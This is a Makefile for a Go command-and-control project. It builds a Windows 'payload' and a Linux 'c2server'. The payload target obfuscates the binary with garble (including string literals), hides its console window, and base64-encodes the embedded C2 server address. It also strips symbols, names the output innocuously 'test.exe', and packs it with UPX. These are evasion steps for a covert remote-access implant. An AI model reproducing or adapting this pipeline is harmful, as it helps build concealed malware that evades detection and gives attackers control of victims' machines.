SERVER ?= 192.168.204.128
GARBLE ?= garble
GARBLE_FLAGS ?= -literals -tiny

.PHONY: all payload server test clean

all: payload server

test:
	go vet ./protocol ./server
	go test ./protocol ./server
	GOOS=windows GOARCH=amd64 go vet ./payload

payload:
	mkdir -p dist
	GOOS=windows GOARCH=amd64 $(GARBLE) $(GARBLE_FLAGS) build -trimpath -ldflags "-s -w -H windowsgui -X main.defaultServer=$$(printf %s '$(SERVER)' | base64 -w0)" -o dist/test.exe ./payload
	upx --best --lzma dist/test.exe

server:
	mkdir -p dist
	GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-s -w" -o dist/c2server ./server

clean:
	rm -rf dist
